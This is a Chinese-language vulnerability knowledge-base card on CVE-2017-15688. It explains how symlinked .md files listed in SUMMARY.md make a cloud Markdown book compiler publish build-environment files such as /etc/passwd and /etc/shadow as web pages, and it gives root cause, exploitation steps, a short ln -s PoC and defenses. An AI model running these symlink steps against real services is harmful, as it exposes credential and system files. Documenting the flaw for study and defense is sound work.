---
id: web-generic-symlink-markdown-book-service-arbitrary-file-read
title: 某在线 Markdown 书籍编译云的符号链接 .md 任意文件读取（CVE-2017-15688）：仓库内 ln -s 目标文件并登记进 SUMMARY.md，云端编译把构建环境文件渲染成公网页面
type: scenario
domain: web
path: web/generic
technique: symlink-markdown-book-build-service-arbitrary-file-read
tags:
- symlink
- arbitrary-file-read
- markdown
- build-service
- cloud-service
- nodejs
- cve
cve:
- CVE-2017-15688
severity: medium
confidence: high
status: verified
created: '2026-12-22'
updated: '2026-12-22'
verification:
  verified_by: verifier-V1502
  verified_at: '2026-12-22T03:23:33+08:00'
  notes: 已对照原文与12张图核对：账号关联建书、ln -s /etc/passwd ./passwd.md（扩展名白名单 .md）、SUMMARY.md 登记、编译回显 /etc/passwd、/etc/shadow、/proc/cpuinfo；白盒 isFile 比较、resolveInRoot 字符串层校验+isInRoot、extsMarkdown 白名单、fsReadFile 无 lstat 判断均与截图一致；LXC 边界与 medium 定级合理。grep 核对：卡内无厂商/产品名字样（原文 CLI 命令已中性化表述为书籍编译 CLI 的 init/serve）。原文未给受影响版本，未设 affected_versions 正确。domain=web 与 path 首段一致。dedup 其余候选（导入软链接、Issue 附件路径遍历、docx 转换器等）非同链，new 成立；dup-scan 无涉及本卡 pair。未在真实环境复现。
url: /docs/web/generic/web-generic-symlink-markdown-book-service-arbitrary-file-read/
draft: false
kb_aliases:
- CVE-2017-15688
- 在线书籍编译 符号链接 任意文件读取
- 符号链接 .md 任意文件读取
- SUMMARY.md 符号链接
- 书籍构建服务 任意文件读取
- 云编译 符号链接 文件读取
---

## 一句话结论

某在线 Markdown 书籍托管/编译云允许用户用自己关联的代码托管仓库建书；在仓库里把页面文件做成指向目标文件的符号链接（`ln -s /etc/passwd ./passwd.md`，后缀必须命中 `.md/.markdown/.mdown` 白名单），并在 `SUMMARY.md` 目录中登记，云端编译时只做字符串层路径校验、不判断是否符号链接，直接把构建容器内该文件内容读入并渲染为公网可访问的 HTML 页面，形成任意文件读取（CVE-2017-15688）。

## 原理

- 攻击面：书籍平台从用户关联的代码托管仓库拉取书籍源并在云端编译（本地书籍编译 CLI 的 `init` / `serve` 命令走同流程）。用户完全控制仓库内容，可提交任意符号链接文件。
- 目录解析：白盒 `SummaryArticle.prototype.isFile(file)` 仅比较 `file.getPath() === this.getPath() && this.getAnchor() === undefined` 判定"这是一个页面文件"，对文件本身的类型（普通文件/符号链接）不做判断。
- 路径校验只到字符串层：`resolveInRoot(root)` 对输入做 `/`、`\` 前缀清洗，`path.join/normalize` 后用 `path.resolve(root, input)` 得到绝对路径，再以 `isInRoot(root, result)` 校验是否出根目录，否则抛 `FileOutOfScopeError`。但 `path.resolve/normalize` 不解析符号链接，链接目标是否在根目录内根本不检查。
- 扩展名白名单：`extsMarkdown.js` 导出 `['.md', '.markdown', '.mdown']`——所以符号链接名必须以 `.md` 等结尾才会被当作 Markdown 页面处理。
- 读取无 lstat：`fsReadFile(filePath)` 经 `getFile(filePath)` 取内容并 `new Buffer(file, 'utf8')` 返回（`fsReadDir`/`fsStatFile` 同层），读取前没有 `lstat`/`isSymbolicLink` 判断，`fs.readFile` 跟随符号链接，于是读到的是链接指向的真实文件（构建容器内任意可读文件）。
- 结果：编译产出的静态页面把文件内容当 Markdown 正文渲染并发布（作者实测读到构建环境的 `/etc/passwd`、`/etc/shadow`、`/proc/cpuinfo`，对应 `tools/passwd.html`、`tools/shadow.html`、`tools/cpuinfo.html` 公网页面）。
- 边界：厂商回复构建在隔离 LXC 环境中进行，`/etc/passwd` 等不含敏感数据，认为不严重；该原语读取范围限于构建容器内可读文件，取不到平台宿主机或其他用户数据，故定级 medium。

## 触发条件

- 平台允许用户绑定代码托管仓库并用其创建/编译书籍（原文要求两个账号关联）。
- 攻击者能向书籍仓库提交任意文件（含符号链接）并 push。
- 平台编译时未对符号链接做检查（原文未给出具体版本号）。
- 符号链接需位于书籍目录并在 `SUMMARY.md` 中登记，文件名后缀为 `.md`/`.markdown`/`.mdown`。
- 构建环境内存在想读的文件（绝对路径可读）。

## 利用步骤

1. 在代码托管平台创建仓库并克隆到本地。
2. 目录内用书籍编译 CLI 的 `init` 初始化书籍（或按平台模板建书）。
3. 在书籍目录创建符号链接：`ln -s /etc/passwd ./passwd.md`（后缀必须为 `.md`；可同法加 `shadow.md`、`cpuinfo.md`）。
4. 编辑根目录 `SUMMARY.md`，把链接文件加入目录结构（如 `* [passwd](tools/passwd.md)`）。
5. 本地用书籍编译 CLI 的 `serve` 编译并访问 `http://localhost:4000/tools/passwd.html`，确认读出的是编译机本机文件（`/etc/passwd`）。
6. `git push` 到代码托管平台，在书籍平台用该仓库创建/编译书籍；访问生成的书页（`.../tools/passwd.html`、`shadow.html`、`cpuinfo.html`）即得构建环境对应文件内容。

## PoC

```bash
# 书籍仓库内
ln -s /etc/passwd ./passwd.md
ln -s /etc/shadow ./shadow.md
ln -s /proc/cpuinfo ./cpuinfo.md
```

```markdown
<!-- SUMMARY.md 目录中登记 -->
* [passwd](tools/passwd.md)
* [shadow](tools/shadow.md)
* [cpuinfo](tools/cpuinfo.md)
```

```text
本地验证：书籍编译 CLI serve 后访问 http://localhost:4000/tools/passwd.html
平台验证：push 后在书籍平台编译，访问生成的 passwd.html / shadow.html / cpuinfo.html
```

## 变体与关联

- 同一"用户可控仓库/压缩包 → 云端编译或构建 → 读本地文件并输出"的流程，若路径校验只做字符串检查而不解析符号链接（如 `path.resolve` + 前缀判断、`isInRoot` 类校验），均可类推：导入导出、CI 构建、文档转换服务。
- 与同目录既有卡《GitLab 项目导入软链接任意文件读取（CVE-2016-9086）》同型：都是"有路径范围校验、但未对符号链接 lstat/realpath"，区别在入口（项目导入导出 vs 书籍仓库编译渲染）与回显方式（报错回显 vs 渲染成 HTML 页面）。
- 原文提到作者此前披露的 CVE-2017-15690 成因几乎一模一样，同属 Linux 下符号链接处理不当。
- 符号链接文件名必须命中扩展名白名单（`.md`/`.markdown`/`.mdown`）才会被当作页面编译，这是该链成立的附加约束。

## 检测与防御

- 编译/读取前对每个文件 `lstat` 判断 `isSymbolicLink()`，是符号链接则跳过或拒绝（原文修补方案）；更严的做法是 `realpath` 后再次 `isInRoot`。
- 在隔离容器内以低权限只读方式构建，构建容器不放任何敏感数据（厂商采用的边界）。
- 对书籍源中的符号链接、指向绝对路径或目录外的链接做审核/告警；限制书籍编译对容器内敏感路径（`/etc/shadow` 等）的读取权限。
- 升级到已修复版本；关注此类"仓库内容 → 云端构建"服务的符号链接与路径穿越问题。
